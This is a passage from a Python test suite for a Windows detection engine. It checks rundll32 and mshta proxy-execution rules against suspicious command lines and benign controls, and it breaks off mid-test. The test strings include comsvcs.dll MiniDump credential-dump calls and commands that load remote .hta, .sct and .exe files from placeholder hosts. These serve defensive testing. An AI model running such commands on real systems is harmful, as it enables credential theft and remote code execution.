"""Rules added for ATT&CK T1218.005/.011 gaps, each with benign controls; no execution."""

from pathlib import Path
import unittest

from detector.detect import detect, read_jsonl
from detector.stream import StreamDetector
from test_detector import network, process
from test_executable_proxy import event

USER_DIR = "C:\\Users\\lab\\Downloads\\"
SYSTEM_DIR = "C:\\Windows\\System32\\"
START = "2026-12-01 08:00:00.000"
OTRF = Path(__file__).resolve().parents[1] / "coverage" / "otrf-events"


def lolbin(name, arguments="", *, image=None, guid="A"):
    return process(guid, image or SYSTEM_DIR + name, f"{name} {arguments}".strip(), time=START,
                   original=name.upper())


def image_load(path, *, signed=True, guid="A", image=SYSTEM_DIR + "rundll32.exe"):
    return {"EventID": 7, "UtcTime": START, "Computer": "LAB-VM", "ProcessGuid": guid, "Image": image,
            "ImageLoaded": path, "Signed": str(signed).lower(),
            "SignatureStatus": "Valid" if signed else "Unavailable"}


def file_create(path, *, second=5, guid="A"):
    return {"EventID": 11, "UtcTime": f"2026-12-01 08:{second // 60:02}:{second % 60:02}.000",
            "Computer": "LAB-VM", "ProcessGuid": guid, "Image": "x", "TargetFilename": path}


def levels(*events):
    return {a["rule_id"]: a["level"] for a in detect(events)[0]["alerts"]}


def alerts(command, directory=None):
    record = event("rundll32.exe " + command)
    if directory is not None:
        record["CurrentDirectory"] = directory
    return {a["rule_id"]: a for a in detect([record])[0]["alerts"]}


class MitreGapRulesTest(unittest.TestCase):
    def check(self, rule, matching, controls):
        for command in matching:
            with self.subTest(match=command):
                self.assertIn(rule, alerts(command))
        for command in controls:
            with self.subTest(control=command):
                self.assertNotIn(rule, alerts(command))

    def test_r8_comsvcs_minidump_by_name_or_ordinal(self):
        self.check("R8", (
            r"C:\Windows\System32\comsvcs.dll, MiniDump 1234 C:\Lab\notepad.dmp full",
            r"comsvcs.dll,minidump 1234 out.dmp full",
            # Whitespace separator, as recorded in the OTRF capture.
            r"C:\windows\System32\comsvcs.dll MiniDump 756 C:\Lab\notepad.dmp full",
            r"comsvcs.dll,#24 1234 out.dmp full",
            r"comsvcs.dll,#+000024 1234 out.dmp full",
            r"comsvcs.dll,#65560 1234 out.dmp full",
        ), (
            "comsvcs.dll,MiniDump", "comsvcs.dll,#25 1234 out.dmp full",
            "comsvcs.dll,DllRegisterServer x", "other.dll,MiniDump 1234 out.dmp full",
            "shell32.dll,#24 x",
        ))
        self.assertEqual(alerts("comsvcs.dll,#24 1 a full")["R8"]["level"], "high")

    def test_r5_uri_targets_and_ie_handlers(self):
        self.check("R5", (
            "url.dll,FileProtocolHandler http://10.0.0.1/page.hta",
            "url.dll,OpenURL file:///C:/Lab/example.vbs",
            "url.dll,OpenURL file://C:/Lab/tool.exe",
            r"ieframe.dll,OpenURL C:\Lab\page.hta",
            r"shdocvw.dll,OpenURL C:\Users\Public\link.url",
            r"ieframe.dll,OpenURL C:\Users\lab\AppData\Local\Temp\link.url",
            r"ieframe.dll,OpenURL \\server\share\link.url",
        ), (
            "url.dll,OpenURL https://example.com/", "url.dll,OpenURL https://example.com/setup.exe",
            # Windows' own handler for ordinary Internet shortcuts.
            r"ieframe.dll,OpenURL C:\Users\lab\Favorites\news.url",
            r"ieframe.dll,OpenURL C:\Users\lab\Desktop\news.url",
        ))

    def test_r9_clickonce_remote_or_drop_zone(self):
        self.check("R9", (
            "dfshim.dll,ShOpenVerbApplication https://example.invalid/app.application",
            r"dfshim.dll,ShOpenVerbShortcut \\server\share\app.appref-ms",
            r"dfshim.dll,ShOpenVerbShortcut C:\Users\Public\app.appref-ms",
        ), (
            # An installed ClickOnce application started from the Start menu.
            r'dfshim.dll,ShOpenVerbShortcut "C:\Users\lab\AppData\Roaming\Microsoft\Windows'
            r'\Start Menu\Programs\Vendor\app.appref-ms"',
            "dfshim.dll,ShOpenVerbApplication", "dfshim.dll,CleanOnlineAppCache",
        ))

    def test_r1_relative_module_uses_current_directory(self):
        for command in ("file.dll,#1", r".\file.dll,Run", r".\shell32.dll,Run", "payload.dat,RunW"):
            with self.subTest(command=command):
                alert = alerts(command, USER_DIR)["R1"]
                self.assertTrue(alert["evidence"]["resolved_module_path"].startswith(USER_DIR))
                self.assertNotIn("R1", alerts(command, SYSTEM_DIR))
                self.assertNotIn("R1", alerts(command))

    def test_r1_system_names_from_user_directory_are_not_flagged(self):
        for command in ("shell32.dll,Control_RunDLL desk.cpl", "shell32,#61", "printui.dll,PrintUIEntry /?",
                        "/d acproxy.dll,PerformAutochkOperations", r"..\..\..\Windows\System32\x.dll,Run"):
            with self.subTest(command=command):
                self.assertNotIn("R1", alerts(command, USER_DIR))

    def test_whitespace_separator_and_comma_paths_with_spaces(self):
        self.check("R1", (r"C:\Users\lab\f.dll Run", r'"C:\Users\lab\my f.dll" #1',
                          r"C:\Users\lab\my f.dll,Run", r"C:\Users\lab\f.dll"),
                   (r"C:\Windows\System32\f.dll Run", r"-localserver 22d8c27b"))

    def test_m2_new_children(self):
        parent = process("A", "mshta.exe", r"mshta.exe C:\Windows\local.hta")
        for image, expected in (("msbuild.exe", True), ("schtasks.exe", True), ("notepad.exe", False)):
            with self.subTest(image=image):
                child = process("B", image, image, parent="mshta.exe", parent_guid="A")
                ids = {a["rule_id"] for a in detect([parent, child])[1]["alerts"]}
                self.assertEqual("M2" in ids, expected)

    def test_m1_user_hta_with_public_connection(self):
        root = process("A", "mshta.exe", r"mshta.exe C:\Users\lab\page.hta")
        system = process("A", "mshta.exe", r"mshta.exe C:\Windows\page.hta")
        ids = lambda *events: {a["rule_id"] for a in detect(events)[0]["alerts"]}
        self.assertIn("M1", ids(root, network("A", "8.8.8.8")))
        self.assertNotIn("M1", ids(root))
        self.assertNotIn("M1", ids(root, network("A", "10.0.0.5")))
        self.assertNotIn("M1", ids(system, network("A", "8.8.8.8")))
        self.assertNotIn("M1", ids(root, network("OTHER", "8.8.8.8")))

    def test_stream_keeps_m1_after_connection_expires(self):
        engine = StreamDetector()
        root = process("A", "mshta.exe", r"mshta.exe C:\Users\lab\page.hta", time="2026-11-05 08:00:00")
        changes = engine.ingest([root, dict(network("A", "8.8.8.8"), UtcTime="2026-11-05 08:00:05")])
        self.assertEqual([c["rule_id"] for c in changes], ["M1"])
        late = process("B", "notepad.exe", "notepad.exe", parent="mshta.exe", parent_guid="A",
                       time="2026-11-05 08:10:00")
        self.assertEqual([c for c in engine.ingest([late]) if c["action"] == "retract"], [])

    def test_paths_are_normalized_before_classification(self):
        self.check("R1", (
            r"C:\Windows\System32\..\..\Users\lab\f.dll,Run", r'"\\?\C:\Users\lab\f.dll",Run',
            r"'\\10.0.0.1\share\f.dll',0", r"\\?\UNC\host\share\f.dll,Run", r"%PUBLIC%\f.dll,Run",
        ), (
            r"\\?\C:\Windows\System32\shell32.dll,SHCreateLocalServerRunDll",
            r"C:\Windows\System32\..\System32\f.dll,Run",
        ))

    def test_r1_unusual_locations_and_streams(self):
        self.check("R1", (
            r"C:\PerfLogs\f.dll,Run", r"C:\f.dll,Run", r"D:\tools\f.dll,Run", r"C:\Windows\infpub.dat,#1 15",
            r"C:\Windows\Tasks\f.dll,Run", r"C:\Windows\System32\spool\drivers\color\f.dll,Run",
            r"C:\Windows\System32\notes.txt:f.dll,Run",
        ), (
            # MSI custom actions and system folders seen in the benign captures.
            r'"C:\Windows\Installer\MSI1A2B.tmp",zzzzInvokeManagedCustomActionOutOfProc SfxCA_1 2 x',
            r"C:\Windows\System32\migration\f.dll,Run", r"C:\Program Files\Vendor\f.dll,Run",
            r"C:\Windows\WinSxS\x\f.dll,Run",
        ))

    def test_known_apis_match_by_suffix_ordinal_and_missing_extension(self):
        for rule, commands in {
            "R3": (r"advpack.dll,RegisterOCX calc.exe", r"ieadvpack,RegisterOCXW C:\Users\lab\x.ocx",
                   "pcwutl.dll,LaunchApplicationW calc.exe", "zipfldr.dll,#1 calc.exe"),
            "R4": (r"advpack.dll,LaunchINFSectionW C:\Lab\x.inf,Install,1,", r"advpack.dll,#8 C:\Lab\x.inf,Install,1,",
                   r"setupapi,InstallHinfSectionW DefaultInstall 128 C:\Lab\x.inf"),
            "R5": (r"url.dll,FileProtocolHandlerA C:\Lab\x.hta", r"url.dll,#111 C:\Lab\x.vbs",
                   r"shell32.dll,ShellExec_RunDLL C:\Lab\x.hta", r"shell32.dll,ShellExec_RunDLLA powershell.exe -c x",
                   r"shell32.dll,#571 mshta", r"shell32.dll,ShellExec_RunDLL C:\Users\lab\tool.exe",
                   "shimgvw.dll,ImageView_Fullscreen http://example.invalid/x.exe",
                   "scrobj.dll,GenerateTypeLib http://example.invalid/x.sct",
                   r"mshtml.dll,PrintHTML \\host\share\x.html"),
            "R6": (r"shell32.dll,Control_RunDLLA C:\x.cpl", r"shell32.dll,#274 C:\Users\lab\x.cpl"),
            "R7": (r"desk.cpl,InstallScreenSaverW C:\Lab\x.scr",),
            "R9": ("dfshim.dll,ShOpenVerbApplicationW https://example.invalid/x.application",),
            "R1": ('mshtml.dll,RunHTMLApplication "x"', "mshtml,#135 x"),
        }.items():
            self.check(rule, commands, ())

    def test_known_apis_ordinary_use_is_quiet(self):
        for command in (
            r"advpack.dll,RegisterOCX C:\Windows\System32\x.ocx", "shell32.dll,ShellExec_RunDLL notepad.exe",
            r"shell32.dll,ShellExec_RunDLL C:\Users\lab\readme.txt", "shell32.dll,ShellExec_RunDLL control.exe",
            r'mshtml.dll,PrintHTML "C:\Users\lab\page.html"', r"shimgvw.dll,ImageView_Fullscreen C:\Users\lab\a.png",
            "shell32.dll,Control_RunDLL timedate.cpl", "shell32.dll,#61", r"shell32.dll,Control_RunDLL desk.cpl,,3",
        ):
            with self.subTest(command=command):
                self.assertEqual(alerts(command), {})

    def test_m6_r10_renamed_or_relocated_binary(self):
        for name, rule in (("mshta.exe", "M6"), ("rundll32.exe", "R10")):
            for image, expected in ((r"C:\Users\lab\svc.exe", "high"), (r"C:\Windows\System32\svc.exe", "high"),
                                    (r"C:\Lab" + "\\" + name, "medium"), (SYSTEM_DIR + name, None),
                                    (r"C:\Windows\SysWOW64" + "\\" + name, None),
                                    (r"C:\Windows\WinSxS\amd64_x" + "\\" + name, None)):
                with self.subTest(image=image, name=name):
                    self.assertEqual(levels(lolbin(name, image=image)).get(rule), expected)

    def test_r11_rundll32_children(self):
        parent = lolbin("rundll32.exe", "f.dll,Run")
        for image, expected in ((SYSTEM_DIR + "cmd.exe", True), (SYSTEM_DIR + "mshta.exe", True),
                                (r"C:\Users\lab\x.exe", True), (SYSTEM_DIR + "notepad.exe", False),
                                (r"C:\Windows\SysWOW64\rundll32.exe", False)):
            with self.subTest(image=image):
                child = process("B", image, "x", parent=parent["Image"], parent_guid="A")
                ids = {a["rule_id"] for a in detect([parent, child])[1]["alerts"]}
                self.assertEqual("R11" in ids, expected)

    def test_m4_file_uri_unusual_location_and_stream(self):
        for tail, rule in ((r"file://host.example.com/share/x.hta", "M1"), (r"C:\x.hta", "M4"), (r"C:\Temp\x.hta", "M4"),
                           (r"C:\Windows\System32\a.txt:x.hta", "M4"), ("file:///C:/Temp/x.hta", "M4")):
            with self.subTest(tail=tail):
                self.assertIn(rule, levels(lolbin("mshta.exe", tail)))
        for tail in (r"C:\Users\lab\x.hta", "file:///C:/Users/lab/x.hta", r"C:\Program Files\Vendor\x.hta"):
            with self.subTest(control=tail):
                self.assertEqual(levels(lolbin("mshta.exe", tail)), {})

    def test_r12_m7_image_loads(self):
        root, hta = lolbin("rundll32.exe", "f.dll,Run"), lolbin("mshta.exe", r"C:\Users\lab\x.hta")
        defender = r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpOAV.dll"
        self.assertEqual(levels(root, image_load(r"C:\Users\lab\f.dll", signed=False)), {"R12": "high"})
        self.assertEqual(levels(root, image_load(r"C:\Users\lab\f.dll")), {"R12": "medium"})
        self.assertEqual(levels(hta, image_load(r"C:\PerfLogs\f.dll", signed=False)), {"M7": "high"})
        self.assertEqual(levels(hta, image_load(SYSTEM_DIR + "scrobj.dll")), {"M7": "medium"})
        for control in (image_load(SYSTEM_DIR + "f.dll"), image_load(defender),
                        image_load(r"C:\Windows\Installer\MSI1.tmp-\Action.dll", signed=False),
                        image_load(r"C:\Users\lab\f.dll", guid="OTHER"), image_load(SYSTEM_DIR + "scrobj.dll")):
            with self.subTest(control=control["ImageLoaded"]):
                self.assertEqual(levels(root, control), {})
        self.assertIn("R12", levels(root, image_load(defender, signed=False)))
        own = r"C:\Users\lab\svc.exe"
        renamed = lolbin("rundll32.exe", image=own)
        self.assertEqual(levels(renamed, image_load(own, image=own)), {"R10": "high", "R14": "medium"})

    def test_r13_m8_file_creation(self):
        root, hta = lolbin("rundll32.exe", "f.dll,Run"), lolbin("mshta.exe", r"C:\Users\lab\x.hta")
        cache = r"C:\Users\lab\AppData\Local\Microsoft\Windows\INetCache\IE\AB12"
        self.assertEqual(levels(root, file_create(r"C:\Lab\notepad.dmp")), {"R13": "high"})
        self.assertEqual(levels(root, file_create(r"C:\Lab\x.js")), {"R13": "medium"})
        self.assertEqual(levels(hta, file_create(r"C:\Lab\x.exe")), {"M8": "medium"})
        self.assertEqual(levels(hta, file_create(cache + r"\x[1].sct")), {"M8": "medium"})
        for control in (file_create(cache + r"\page[1].js"), file_create(cache + r"\clock[1].hta"),
                        file_create(r"C:\Lab\report.txt"), file_create(r"C:\Lab\x.exe", second=61),
                        file_create(r"C:\Lab\x.exe", guid="OTHER")):
            with self.subTest(control=control["TargetFilename"]):
                self.assertEqual(levels(hta, control), {})

    @unittest.skipUnless(OTRF.exists(), "third-party logs are kept locally")
    def test_public_captures_with_image_and_file_events(self):
        expected = {"cmd_mshta_javascript_getobject_sct": {"M1", "M7", "M8"},
                    "psh_lsass_memory_dump_comsvcs": {"R8", "R13"}}
        for name, rules in expected.items():
            with self.subTest(capture=name):
                rows = detect(read_jsonl(OTRF / f"{name}.jsonl"))
                self.assertLessEqual(rules, {a["rule_id"] for row in rows for a in row["alerts"]})
        rows = detect(read_jsonl(OTRF / "cmd_mshta_vbscript_execute_psh.jsonl"))
        self.assertNotIn("M7", {a["rule_id"] for row in rows for a in row["alerts"]})

    def test_stream_matches_offline_for_side_events_in_any_order(self):
        root = lolbin("rundll32.exe", "f.dll,Run")
        signed, unsigned = (image_load(r"C:\Users\lab\a.dll"), image_load(r"C:\Users\lab\b.dll", signed=False))
        dropped, noise = file_create(r"C:\Lab\x.exe"), image_load(SYSTEM_DIR + "kernel32.dll")
        offline = levels(root, signed, unsigned, dropped, noise)
        for order in ((root, signed, unsigned, dropped, noise), (noise, dropped, unsigned, signed, root),
                      (signed, root, dropped, unsigned)):
            engine, active = StreamDetector(), {}
            for event in order:
                for change in engine.ingest([event]):
                    self.assertEqual(change["action"], "upsert")
                    active[change["rule_id"]] = change["alert"]["level"]
            self.assertEqual(active, offline)
        restored = StreamDetector.restore(engine.snapshot())
        self.assertEqual(restored.side_events, engine.side_events)
        self.assertEqual(len(engine.records), 4)


class SecondRoundRuleTests(unittest.TestCase):
    def check(self, record, expected):
        self.assertEqual({a["rule_id"] for a in detect([record])[0]["alerts"]}, expected)
        stream = StreamDetector()
        self.assertEqual({c["rule_id"] for c in stream.ingest([record])}, expected)

    def test_rundll32_without_arguments(self):
        for command in ("rundll32.exe", '"C:\\Windows\\System32\\rundll32.exe" ', "rundll32"):
            self.check({**lolbin("rundll32.exe"), "CommandLine": command}, {"R14"})
        self.check(lolbin("rundll32.exe", "shell32.dll,Control_RunDLL"), set())
        self.check({**lolbin("rundll32.exe"), "CommandLine": ""}, set())
        self.check({**lolbin("mshta.exe"), "CommandLine": "mshta.exe"}, set())

    def test_mshta_opened_by_office(self):
        hta = lolbin("mshta.exe", r"C:\Users\lab\Documents\form.hta")
        for parent in ("ONENOTE.EXE", "WINWORD.EXE"):
            self.check({**hta, "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\" + parent}, {"M9"})
        self.check({**hta, "ParentImage": r"C:\Windows\explorer.exe"}, set())


def findings(*events):
    """Alerting and low levels of the first process, checked against the stream."""
    row = detect(events)[0]
    alerts = {a["rule_id"]: a["level"] for a in row["alerts"]}
    low = {a["rule_id"] for a in row.get("low_signals", [])}
    key = row["ProcessGuid"]
    for order in (events, events[::-1]):
        stream, active = StreamDetector(), {}
        for record in order:
            for change in stream.ingest([record]):
                if change["ProcessGuid"] == key:
                    active.pop(change["rule_id"], None)
                    if change["action"] != "retract":
                        active[change["rule_id"]] = change["alert"]["level"]
        assert active == {**alerts, **dict.fromkeys(low, "low")}, (active, alerts, low)
    return alerts, low


class ThirdRoundRuleTests(unittest.TestCase):
    """Remote parents, incomplete DLL calls, browser cache and the low level."""

    def child(self, command, image="C:\\Windows\\System32\\cmd.exe"):
        return process("B", image, command, parent=SYSTEM_DIR + "mshta.exe", parent_guid="A", time=START)

    def test_remote_management_parent(self):
        for binary, rule, tail in (("mshta.exe", "M10", r"C:\Windows\System32\a.hta"),
                                   ("rundll32.exe", "R15", r"C:\Windows\System32\vendor\x.dll,Run")):
            for parent in ("WmiPrvSE.exe", "services.exe", "wsmprovhost.exe", "mmc.exe", "spoolsv.exe"):
                record = {**lolbin(binary, tail), "ParentImage": SYSTEM_DIR + parent}
                self.assertEqual(findings(record), ({rule: "medium"}, set()))
            for parent in ("explorer.exe", "svchost.exe", "cmd.exe"):
                self.assertEqual(findings({**lolbin(binary, tail), "ParentImage": SYSTEM_DIR + parent}), ({}, set()))

    def test_remote_system_module_is_low_except_from_the_spooler(self):
        for parent, tail, low in (("WmiPrvSE.exe", "printui.dll,PrintUIEntry /ga", True), ("mmc.exe", r"C:\Windows\System32\printui.dll,PrintUIEntry /ga", True),
                                  ("WmiPrvSE.exe", "vendor.dll,Run", False), ("spoolsv.exe", "shell32.dll,Control_RunDLL appwiz.cpl", False)):
            with self.subTest(parent=parent, tail=tail):
                record = {**lolbin("rundll32.exe", tail), "ParentImage": SYSTEM_DIR + parent}
                self.assertEqual(findings(record), ({}, {"R15"}) if low else ({"R15": "medium"}, set()))
        bare = {**lolbin("rundll32.exe"), "ParentImage": SYSTEM_DIR + "services.exe"}
        self.assertEqual(findings(bare), ({"R14": "medium", "R15": "medium"}, set()))

    def test_remote_parent_is_low_for_installed_software(self):
        for binary, rule, tail, parent, low in (
                ("mshta.exe", "M10", r'"C:\Program Files\Vendor\notice.hta"', "WmiPrvSE.exe", True),
                ("rundll32.exe", "R15", r"C:\Program Files (x86)\Vendor\x.dll,Run", "services.exe", True),
                ("rundll32.exe", "R15", r"C:\Program Files\Vendor\x.dll,Run", "spoolsv.exe", False),
                ("mshta.exe", "M10", r'"C:\Program Files\Vendor\notice.hta"', "spoolsv.exe", False),
                ("mshta.exe", "M10", r'"C:\Windows\System32\a.hta" "C:\Program Files\Vendor\b.hta"', "WmiPrvSE.exe", False)):
            with self.subTest(tail=tail, parent=parent):
                record = {**lolbin(binary, tail), "ParentImage": SYSTEM_DIR + parent}
                self.assertEqual(findings(record), ({}, {rule}) if low else ({rule: "medium"}, set()))
        # Leaving Program Files through ".." is not installed software.
        escaped = {**lolbin("rundll32.exe", r"C:\Program Files\..\Users\Public\x.dll,Run"), "ParentImage": SYSTEM_DIR + "WmiPrvSE.exe"}
        self.assertEqual(findings(escaped)[0], {"R1": "medium", "R15": "medium"})

    def test_mshta_started_by_a_program_in_a_drop_zone(self):
        note = r'"C:\Users\lab\Desktop\note.hta"'
        for parent, match in ((r"C:\Temp\locker.exe", True), (r"C:\Users\Public\a.exe", True), (r"\\host\share\a.exe", True),
                              (r"C:\Users\lab\AppData\Local\Temp\is-1.tmp\a.exe", True), (r"C:\Windows\explorer.exe", False),
                              (r"C:\Program Files\Vendor\a.exe", False), (r"C:\Users\lab\AppData\Local\Vendor\a.exe", False)):
            with self.subTest(parent=parent):
                self.assertEqual(findings({**lolbin("mshta.exe", note), "ParentImage": parent}), ({"M10": "medium"} if match else {}, set()))
        installed = {**lolbin("mshta.exe", r'"C:\Program Files\Vendor\a.hta"'), "ParentImage": r"C:\Temp\a.exe"}
        self.assertEqual(findings(installed), ({"M10": "medium"}, set()))
        # Installers commonly run rundll32 from Temp, so the parent folder says nothing there.
        self.assertEqual(findings({**lolbin("rundll32.exe", "printui.dll,PrintUIEntry /im"), "ParentImage": r"C:\Temp\setup.exe"}), ({}, set()))

    def test_launcher_script_written_by_mshta_is_low(self):
        hta = lolbin("mshta.exe", r"C:\Users\lab\x.hta")
        for names, low in (((r"C:\Users\lab\run.bat",), True), ((r"C:\Users\lab\run.cmd", r"C:\Users\lab\b.bat"), True),
                           ((r"C:\Users\lab\run.vbs",), False), ((r"C:\Users\lab\run.bat", r"C:\Users\lab\x.exe"), False)):
            with self.subTest(names=names):
                self.assertEqual(findings(hta, *map(file_create, names)), ({}, {"M8"}) if low else ({"M8": "medium"}, set()))
        self.assertEqual(levels(lolbin("rundll32.exe", "f.dll,Run"), file_create(r"C:\Users\lab\run.bat")), {"R13": "medium"})

    def test_relative_module_without_export_or_library_extension(self):
        for tail, low in (("evil.dll", True), ('"evil.dll"', True), (r"..\evil.dll", True), ("evil.dll,", True),
                          ("evil.dat,Run", False), ("x.tmp Start", False)):
            with self.subTest(match=tail):
                self.assertEqual(findings(lolbin("rundll32.exe", tail)), ({}, {"R16"}) if low else ({"R16": "medium"}, set()))
        for tail in ("evil.dll,Run", "evil,Run", "shell32.dll", r"C:\Windows\System32\x.dll", "printui.dll,PrintUIEntry /im",
                     r"shell32.dll,OpenAs_RunDLL C:\a.xyz", "user32.dll LockWorkStation", "-sta {GUID}", "/?",
                     "PhotoViewer.dll, ImageView_Fullscreen x", r"\Windows\System32\x.tmp,Run"):
            with self.subTest(control=tail):
                self.assertNotIn("R16", findings(lolbin("rundll32.exe", tail))[0])

    def test_hta_from_browser_cache(self):
        for folder in (r"AppData\Local\Microsoft\Windows\INetCache\IE\AB12", r"AppData\Local\Microsoft\Windows\Temporary Internet Files\Content.IE5\AB",
                       r"AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12"):
            record = lolbin("mshta.exe", f'"C:\\Users\\lab\\{folder}\\form[1].hta"')
            self.assertEqual(findings(record), ({"M4": "medium"}, set()))
        self.assertEqual(findings(lolbin("mshta.exe", r"C:\Users\lab\Downloads\form.hta")), ({}, set()))

    def test_internal_source_is_low_until_corroborated(self):
        for tail in ("http://10.1.2.3/app.hta", r"\\fileserver\apps\app.hta", r"\\192.168.1.5\apps\app.hta"):
            root = lolbin("mshta.exe", tail)
            with self.subTest(tail=tail):
                self.assertEqual(findings(root), ({}, {"M1"}))
                self.assertEqual(findings(root, self.child("cmd.exe /c ipconfig > a.txt")), ({}, {"M1"}))
                self.assertEqual(findings(root, self.child("cmd.exe /c start x")), ({"M1": "medium"}, set()))
                self.assertEqual(findings(root, {**network("A", "8.8.8.8"), "UtcTime": START}), ({"M1": "medium"}, set()))
        for tail in ("http://203.0.113.9.example.com/app.hta", "http://10.1.2.3/a.hta https://example.com/b.hta",
                     r"\\host.example.com\apps\app.hta", r"\\PC-01\C$\app.hta", r"\\intranet@SSL\DavWWWRoot\app.hta",
                     'javascript:x("http://10.1.2.3/a.sct")'):
            with self.subTest(tail=tail):
                self.assertEqual(findings(lolbin("mshta.exe", tail)), ({"M1": "medium"}, set()))

    def test_module_signed_under_its_own_name_is_low(self):
        path = r"C:\Users\lab\App\vendor.dll"
        root = lolbin("rundll32.exe", path + ",Run")
        load = {**image_load(path), "OriginalFileName": "Vendor.dll"}
        self.assertEqual(findings(root), ({"R1": "medium"}, set()))
        self.assertEqual(findings(root, load), ({}, {"R1", "R12"}))
        for changed, level in (({"OriginalFileName": "COMCTL32.DLL"}, "medium"), ({"OriginalFileName": "-"}, "medium"),
                               ({"Signed": "false"}, "high"), ({"SignatureStatus": "Revoked"}, "high")):
            with self.subTest(changed=changed):
                self.assertEqual(findings(root, {**load, **changed}), ({"R1": "medium", "R12": level}, set()))
        # A trusted DLL loaded next to the module says nothing about the module.
        other = {**image_load(r"C:\Users\lab\App\helper.dll"), "OriginalFileName": "helper.dll"}
        self.assertEqual(findings(root, other), ({"R1": "medium"}, {"R12"}))

    def test_diagnostic_child_is_low(self):
        root = lolbin("mshta.exe", r"C:\Users\lab\tool.hta")
        for command, low in ((r"cmd.exe /c ipconfig /all > C:\Users\lab\net.txt", True), ('"C:\\Windows\\System32\\cmd.exe" /c ping -n 1 10.0.0.1', True),
                             ("cmd.exe /c ping 10.0.0.1 & calc.exe", False), (r"cmd.exe /c ping\..\calc.exe", False),
                             ("cmd.exe /c whoami", False), ("cmd.exe /k ipconfig", False), ("cmd.exe /c ipconfig.bat", False)):
            with self.subTest(command=command):
                row = detect([root, self.child(command)])[1]
                self.assertEqual([a["level"] for a in row["alerts"]], [] if low else ["high"])
                self.assertEqual([a["rule_id"] for a in row.get("low_signals", [])], ["M2"] if low else [])
        powershell = self.child("powershell.exe /c ping 10.0.0.1", r"C:\Windows\System32\powershell.exe")
        self.assertEqual(levels(powershell), {"M2": "medium"})

    def test_other_low_cases_and_their_limits(self):
        for binary, tail, rule, low in (
                ("rundll32.exe", r"desk.cpl,InstallScreenSaver C:\Windows\System32\Bubbles.scr", "R7", True),
                ("rundll32.exe", r"desk.cpl,InstallScreenSaver C:\Windows\System32\..\Temp\x.scr", "R7", False),
                ("rundll32.exe", "dfshim.dll,ShOpenVerbApplication http://10.1.2.3/a.application", "R9", True),
                ("rundll32.exe", "dfshim.dll,ShOpenVerbApplication https://example.com/a.application", "R9", False),
                ("mshta.exe", r"C:\Users\lab\Documents\help.html", "M4", True),
                ("mshta.exe", r"C:\Users\lab\AppData\Local\Temp\help.html", "M4", False),
                ("mshta.exe", r"C:\Users\lab\Documents\help.txt", "M4", False)):
            with self.subTest(tail=tail):
                self.assertEqual(findings(lolbin(binary, tail)), ({}, {rule}) if low else ({rule: "medium"}, set()))


class FourthRoundRuleTests(unittest.TestCase):
    """R13 on .NET MSI packages and R5 on WebDAV cookies."""

    def test_r13_ignores_only_the_unpack_folder_of_the_running_msi_package(self):
        package = r"C:\Windows\Installer\MSI5FB0.tmp"
        action = f'"{package}",zzzzInvokeManagedCustomActionOutOfProc SfxCA_5793062 250 Setup!Setup.Run'
        root = {**lolbin("rundll32.exe", action), "ParentImage": r"C:\Windows\SysWOW64\msiexec.exe"}
        unpacked = file_create(package + "-\\Setup.dll")
        self.assertEqual(findings(root, unpacked, file_create(package + "-\\CustomAction.config")), ({}, set()))
        for path in (r"C:\Windows\Installer\MSI1111.tmp-\Setup.dll", package + "-\\Setup.exe", package + "-\\Setup.dmp",
                     package + "-\\sub\\Setup.dll", package + r"-\..\x.dll", r"C:\Lab\Setup.dll"):
            with self.subTest(path=path):
                alerts = findings(root, unpacked, file_create(path))[0]
                self.assertEqual(alerts, {"R13": "high" if path.endswith(".dmp") else "medium"})
        # The evidence names the other file only.
        (alert,) = detect([root, unpacked, file_create(r"C:\Lab\Setup.dll")])[0]["alerts"]
        self.assertEqual([i["TargetFilename"] for i in alert["evidence"]["files_created"]], [r"C:\Lab\Setup.dll"])
        self.assertIn("R13", findings({**root, "ParentImage": SYSTEM_DIR + "cmd.exe"}, unpacked)[0])
        self.assertIn("R13", findings({**root, "CommandLine": r"rundll32.exe C:\Lab\MSI5FB0.tmp,Run"},
                                      file_create(r"C:\Lab\MSI5FB0.tmp-\Setup.dll"))[0])
        hta = {**lolbin("mshta.exe", f'"{package}"'), "ParentImage": r"C:\Windows\SysWOW64\msiexec.exe"}
        self.assertEqual(findings(hta, file_create(r"C:\Windows\Installer\MSI1111.tmp-\Setup.dll"))[0].get("M8"), "medium")

    def test_r5_webdav_cookie_outside_the_webclient_service(self):
        call = "davclnt.dll,DavSetCookie 10.0.1.14 http://10.0.1.14/foo"
        for tail, parent, match in (
                (call, SYSTEM_DIR + "cmd.exe", True), (call, r"C:\Users\Public\svchost.exe", True),
                (SYSTEM_DIR + call, r"C:\Program Files\Microsoft Office\OUTLOOK.EXE", True),
                (call.replace("davclnt.dll", "davclnt"), SYSTEM_DIR + "cmd.exe", True),
                (call, SYSTEM_DIR + "svchost.exe", False), (call, "", False), (call, "-", False),
                ("davclnt.dll,DavSetCookie", SYSTEM_DIR + "cmd.exe", False),
                ("davclnt.dll,Other 10.0.1.14", SYSTEM_DIR + "cmd.exe", False)):
            with self.subTest(tail=tail, parent=parent):
                self.assertEqual(findings({**lolbin("rundll32.exe", tail), "ParentImage": parent}),
                                 ({"R5": "medium"} if match else {}, set()))



class FifthRoundRuleTests(unittest.TestCase):
    """R6 on the 32-bit relaunch, R1 on short Program Files names, R15 on two Windows tasks."""

    def test_r6_reads_the_32_bit_relaunch_of_a_control_panel_file(self):
        for module in (r'"C:\Windows\SysWOW64\shell32.dll"', "shell32.dll", "shell32"):
            for target, match in ((r"C:\Users\lab\x.cpl,", True), (r".\UUIz.s7", True), (r"\\host\share\x.cpl", True),
                                  (r"C:\Windows\System32\main.cpl", False), (r'"C:\Program Files\Vendor\panel.cpl"', False),
                                  ("timedate.cpl,,0", False), ("", False)):
                with self.subTest(module=module, target=target):
                    self.assertEqual(findings(lolbin("rundll32.exe", f"{module},#44 {target}")), ({"R6": "medium"} if match else {}, set()))
        # Every DLL numbers its functions on its own.
        self.assertEqual(findings(lolbin("rundll32.exe", r"user32.dll,#44 C:\Users\lab\x.cpl")), ({}, set()))

    def test_r1_short_program_files_name_is_low_only_for_a_caller_in_that_folder(self):
        x86, x64, temp = r"C:\Program Files (x86)\V\a.exe", r"C:\Program Files\V\a.exe", r"C:\Users\lab\AppData\Local\Temp\a.exe"
        for call, parent, low in (
                (r'"C:\PROGRA~2\V\x.dll",Run 01', x86, True), (r"c:\progra~1\V\x.dll,Run", x64, True),
